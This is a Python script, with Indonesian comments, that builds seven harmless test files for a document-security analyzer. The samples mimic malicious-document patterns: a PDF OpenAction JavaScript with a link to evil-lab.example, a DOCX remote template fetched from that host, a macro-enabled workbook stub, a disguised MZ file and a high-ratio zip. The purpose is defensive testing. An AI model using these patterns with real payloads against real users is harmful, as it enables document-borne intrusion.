"""Buat sampel uji aman T1 sampai T7 (hanya stdlib: zipfile, struct).

Semua berkas adalah konstruksi sintetis tanpa makro, skrip, atau program
berbahaya. Dipakai untuk demo dan pengujian alur Intake + analyzer statis.
"""

from __future__ import annotations

import argparse
import struct
from io import BytesIO
from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile

XH = '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
NS_PKG = "http://schemas.openxmlformats.org/package/2006/relationships"
RT = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/"


def _rels(items: list[tuple[str, str, str, str]]) -> str:
    """Bangun .rels: (id, type, target, target_mode)."""
    body = "".join(
        f'<Relationship Id="{rid}" Type="{rtype}" Target="{target}"'
        + (f' TargetMode="{mode}"' if mode else "")
        + "/>"
        for rid, rtype, target, mode in items
    )
    return XH + f'<Relationships xmlns="{NS_PKG}">{body}</Relationships>'


def _core_xml(
    *,
    title: str = "",
    creator: str = "",
    last: str = "",
    rev: str = "",
    created: str = "",
    modified: str = "",
) -> str:
    parts = [
        f"<dc:title>{title}</dc:title>" if title else "",
        f"<dc:creator>{creator}</dc:creator>" if creator else "",
        f"<cp:lastModifiedBy>{last}</cp:lastModifiedBy>" if last else "",
        f"<cp:revision>{rev}</cp:revision>" if rev else "",
        (
            f'<dcterms:created xsi:type="dcterms:W3CDTF">{created}</dcterms:created>'
            if created
            else ""
        ),
        (
            f'<dcterms:modified xsi:type="dcterms:W3CDTF">{modified}</dcterms:modified>'
            if modified
            else ""
        ),
    ]
    return (
        XH
        + '<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"'
        + ' xmlns:dc="http://purl.org/dc/elements/1.1/"'
        + ' xmlns:dcterms="http://purl.org/dc/terms/"'
        + ' xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">'
        + "".join(parts)
        + "</cp:coreProperties>"
    )


def _app_xml(*, app: str = "", ver: str = "", company: str = "") -> str:
    parts = [
        f"<Application>{app}</Application>" if app else "",
        f"<AppVersion>{ver}</AppVersion>" if ver else "",
        f"<Company>{company}</Company>" if company else "",
    ]
    return (
        XH
        + '<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties">'
        + "".join(parts)
        + "</Properties>"
    )


def _write_zip(path: Path | BytesIO, files: list[tuple[str, bytes | str]]) -> None:
    with ZipFile(path, "w", ZIP_DEFLATED) as archive:
        for name, data in files:
            archive.writestr(
                name,
                data.encode("utf-8") if isinstance(data, str) else data,
                compress_type=ZIP_DEFLATED,
            )


def _mk_jpeg_gps() -> bytes:
    """JPEG stub dengan EXIF GPS buatan sendiri (bukan gambar yang dirender)."""
    t = bytearray(128)
    struct.pack_into("<4sI", t, 0, b"II\x2a\x00", 8)
    struct.pack_into("<HHI", t, 8, 1, 0x8825, 4)
    struct.pack_into("<II", t, 14, 1, 26)  # count=1, offset GPS IFD=26
    struct.pack_into("<I", t, 22, 0)  # next IFD
    struct.pack_into("<H", t, 26, 4)  # 4 entri GPS

    def entry(index: int, tag: int, typ: int, count: int, value: int | bytes) -> None:
        offset = 28 + index * 12
        struct.pack_into("<HHI", t, offset, tag, typ, count)
        if isinstance(value, bytes):
            t[offset + 8 : offset + 8 + len(value)] = value
        else:
            struct.pack_into("<I", t, offset + 8, value)

    entry(0, 1, 2, 2, b"S")
    entry(1, 2, 5, 3, 80)
    entry(2, 3, 2, 2, b"E")
    entry(3, 4, 5, 3, 104)
    for offset, ratios in (
        (80, ((7, 1), (3, 1), (36, 10))),
        (104, ((110, 1), (26, 1), (15, 1))),
    ):
        for index, (num, den) in enumerate(ratios):
            struct.pack_into("<II", t, offset + index * 8, num, den)

    app1 = b"\xff\xe1" + struct.pack(">H", 2 + 6 + len(t)) + b"Exif\x00\x00" + bytes(t)
    # SOS minimal agar pembaca EXIF (piexif/Pillow) mengenali segmen APP1.
    sos = b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00"
    return b"\xff\xd8" + app1 + sos + b"\xff\xd9"


def _mk_docx(
    *,
    core: dict[str, str] | None = None,
    app: dict[str, str] | None = None,
    body: str | None = None,
    extra: list[tuple[str, bytes | str]] | None = None,
) -> bytes:
    """Bangun DOCX minimal dengan docProps opsional."""
    ct = (
        XH
        + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        + '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        + '<Default Extension="xml" ContentType="application/xml"/>'
        + '<Default Extension="jpg" ContentType="image/jpeg"/>'
        + '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
        + '<Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>'
        + '<Override PartName="/docProps/app.xml" ContentType="application/vnd.openxmlformats-officedocument.extended-properties+xml"/>'
        + "</Types>"
    )
    root_rels = _rels(
        [
            ("rId1", RT + "officeDocument", "word/document.xml", ""),
            (
                "rId2",
                "http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties",
                "docProps/core.xml",
                "",
            ),
            ("rId3", RT + "extended-properties", "docProps/app.xml", ""),
        ]
    )
    document = (
        XH
        + '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        + "<w:body>"
        + (body or "<w:p><w:r><w:t>Dokumen contoh DocSentinel</w:t></w:r></w:p>")
        + "</w:body></w:document>"
    )
    files: list[tuple[str, bytes | str]] = [
        ("[Content_Types].xml", ct),
        ("_rels/.rels", root_rels),
        ("word/document.xml", document),
        ("docProps/core.xml", _core_xml(**(core or {}))),
        ("docProps/app.xml", _app_xml(**(app or {}))),
    ]
    files.extend(extra or [])
    buf = BytesIO()
    _write_zip(buf, files)
    return buf.getvalue()


PDF_HEAD = "%PDF-1.4\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R "
PDF_TAIL = (
    "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n"
    "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>\nendobj\n"
)


def build_t1() -> tuple[str, bytes]:
    """T1: PDF teks bersih, risiko 0."""
    body = (
        PDF_HEAD
        + ">>\nendobj\n"
        + PDF_TAIL
        + "4 0 obj\n<< /Title (Laporan Triwulan) /Author (Bagian Keuangan) "
        + "/Producer (LibreOffice 24.2) >>\nendobj\n"
        + "trailer\n<< /Root 1 0 R /Info 4 0 R >>\n%%EOF\n"
    )
    return "T1_pdf_bersih.pdf", body.encode("latin-1")


def build_t2() -> tuple[str, bytes]:
    """T2: PDF dengan OpenAction + JS uji + URI ke evil-lab.example."""
    body = (
        PDF_HEAD
        + "/OpenAction 5 0 R >>\nendobj\n"
        + PDF_TAIL
        + "4 0 obj\n<< /Author (Tim Lab) /Producer (make_samples) >>\nendobj\n"
        + "5 0 obj\n<< /S /JavaScript /JS (app.alert\\('Uji DocSentinel: tidak berbahaya'\\);) >>\nendobj\n"
        + "6 0 obj\n<< /Type /Annot /Subtype /Link /A << /S /URI /URI (http://evil-lab.example/lapor?id=1) >> >>\nendobj\n"
        + "trailer\n<< /Root 1 0 R /Info 4 0 R >>\n%%EOF\n"
    )
    return "T2_pdf_openaction_js.pdf", body.encode("latin-1")


def build_t3() -> tuple[str, bytes]:
    """T3: DOCX remote template ke evil-lab.example."""
    extra = [
        (
            "word/settings.xml",
            XH
            + '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
            + ' xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            + '<w:attachedTemplate r:id="rId1"/></w:settings>',
        ),
        (
            "word/_rels/settings.xml.rels",
            _rels(
                [
                    (
                        "rId1",
                        RT + "attachedTemplate",
                        "http://evil-lab.example/tpl/invoice.dotm",
                        "External",
                    )
                ]
            ),
        ),
    ]
    return (
        "T3_docx_remote_template.docx",
        _mk_docx(
            core={
                "creator": "Admin",
                "created": "2026-12-01T08:00:00Z",
                "modified": "2026-12-01T08:05:00Z",
            },
            app={"app": "Microsoft Office Word"},
            extra=extra,
        ),
    )


def build_t4() -> tuple[str, bytes]:
    """T4: XLSX stub vbaProject.bin + sheet hidden + link eksternal."""
    ct = (
        XH
        + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        + '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        + '<Default Extension="xml" ContentType="application/xml"/>'
        + '<Default Extension="bin" ContentType="application/vnd.ms-office.vbaProject"/>'
        + '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/>'
        + "</Types>"
    )
    ns_x = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    ns_r = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
    workbook = (
        XH
        + f'<workbook xmlns="{ns_x}" xmlns:r="{ns_r}"><sheets>'
        + '<sheet name="Ringkasan" sheetId="1" r:id="rId1"/>'
        + '<sheet name="Data" sheetId="2" state="hidden" r:id="rId2"/>'
        + "</sheets></workbook>"
    )
    wb_rels = _rels(
        [
            ("rId1", RT + "worksheet", "worksheets/sheet1.xml", ""),
            ("rId2", RT + "worksheet", "worksheets/sheet2.xml", ""),
            ("rId3", RT + "externalLink", "externalLinks/externalLink1.xml", ""),
            ("rId4", RT + "vbaProject", "vbaProject.bin", ""),
        ]
    )
    link_rels = _rels(
        [
            (
                "rId1",
                RT + "externalLinkPath",
                "http://data.contoh.example/laporan.xlsx",
                "External",
            )
        ]
    )
    files = [
        ("[Content_Types].xml", ct),
        ("_rels/.rels", _rels([("rId1", RT + "officeDocument", "xl/workbook.xml", "")])),
        ("xl/workbook.xml", workbook),
        ("xl/_rels/workbook.xml.rels", wb_rels),
        ("xl/worksheets/sheet1.xml", f'<worksheet xmlns="{ns_x}"/>'),
        ("xl/worksheets/sheet2.xml", f'<worksheet xmlns="{ns_x}"/>'),
        ("xl/externalLinks/externalLink1.xml", f'<externalLink xmlns="{ns_x}"/>'),
        ("xl/externalLinks/_rels/externalLink1.xml.rels", link_rels),
        # Stub teks placeholder: BUKAN makro VBA.
        ("xl/vbaProject.bin", b"DOCSENTINEL-TEST-STUB: placeholder, bukan makro nyata"),
        ("docProps/core.xml", _core_xml(creator="Tim Penjualan")),
    ]
    buf = BytesIO()
    _write_zip(buf, files)
    return "T4_xlsx_stub_hidden_link.xlsx", buf.getvalue()


def build_t5() -> tuple[str, bytes]:
    """T5: DOCX metadata bocor (privasi 100, risiko 0)."""
    body = (
        "<w:p><w:r><w:t>Penawaran harga </w:t></w:r>"
        '<w:ins w:id="1" w:author="Budi"><w:r><w:t>diskon 15%</w:t></w:r></w:ins>'
        '<w:del w:id="2" w:author="Siti"><w:r><w:delText>margin 32%</w:delText></w:r></w:del>'
        '<w:ins w:id="3" w:author="Siti"><w:r><w:t> untuk klien</w:t></w:r></w:ins></w:p>'
    )
    comments = (
        XH
        + '<w:comments xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        + '<w:comment w:id="0" w:author="Budi"><w:p><w:r><w:t>Jangan kirim angka internal ke klien</w:t></w:r></w:p></w:comment>'
        + '<w:comment w:id="1" w:author="Siti"><w:p><w:r><w:t>Cek ulang dengan Pak Dedi</w:t></w:r></w:p></w:comment>'
        + "</w:comments>"
    )
    extra = [
        ("word/comments.xml", comments),
        ("word/media/image1.jpg", _mk_jpeg_gps()),
    ]
    return (
        "T5_docx_metadata_bocor.docx",
        _mk_docx(
            core={
                "title": "Proposal Klien",
                "creator": "Budi Santoso",
                "last": "Siti Rahma",
                "rev": "14",
                "created": "2026-10-02T03:10:00Z",
                "modified": "2026-11-28T09:41:00Z",
            },
            app={
                "app": "Microsoft Office Word",
                "ver": "16.0000",
                "company": "PT Contoh Nusantara",
            },
            body=body,
            extra=extra,
        ),
    )


def build_t6() -> tuple[str, bytes]:
    """T6: .pdf palsu berisi header MZ (bukan program nyata)."""
    return (
        "T6_pdf_palsu_mz.pdf",
        b"MZ\x90\x00DOCSENTINEL-TEST: bukan PDF, bukan program nyata",
    )


def build_t7() -> tuple[str, bytes]:
    """T7: OOXML kecil dengan satu entri 20 MB nol (rasio > 100:1)."""
    buf = BytesIO()
    _write_zip(
        buf,
        [
            ("[Content_Types].xml", XH + '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'),
            ("word/padding.bin", b"\x00" * (20 * 1024 * 1024)),
        ],
    )
    return "T7_ooxml_rasio_ekstrem.docx", buf.getvalue()


BUILDERS = (
    build_t1,
    build_t2,
    build_t3,
    build_t4,
    build_t5,
    build_t6,
    build_t7,
)


def build_all(out_dir: Path) -> dict[str, Path]:
    """Tulis T1 sampai T7 ke out_dir dan kembalikan peta kode -> path."""

    out_dir.mkdir(parents=True, exist_ok=True)
    result: dict[str, Path] = {}
    for index, builder in enumerate(BUILDERS, start=1):
        name, content = builder()
        path = out_dir / name
        path.write_bytes(content)
        result[f"T{index}"] = path
    return result


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Buat sampel uji aman T1-T7.")
    parser.add_argument(
        "--out",
        type=Path,
        default=Path(__file__).resolve().parent.parent / "samples",
        help="Direktori tujuan (default: samples/).",
    )
    args = parser.parse_args(argv)
    paths = build_all(args.out)
    for code, path in paths.items():
        print(f"{code}: {path.name} ({path.stat().st_size} byte)")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
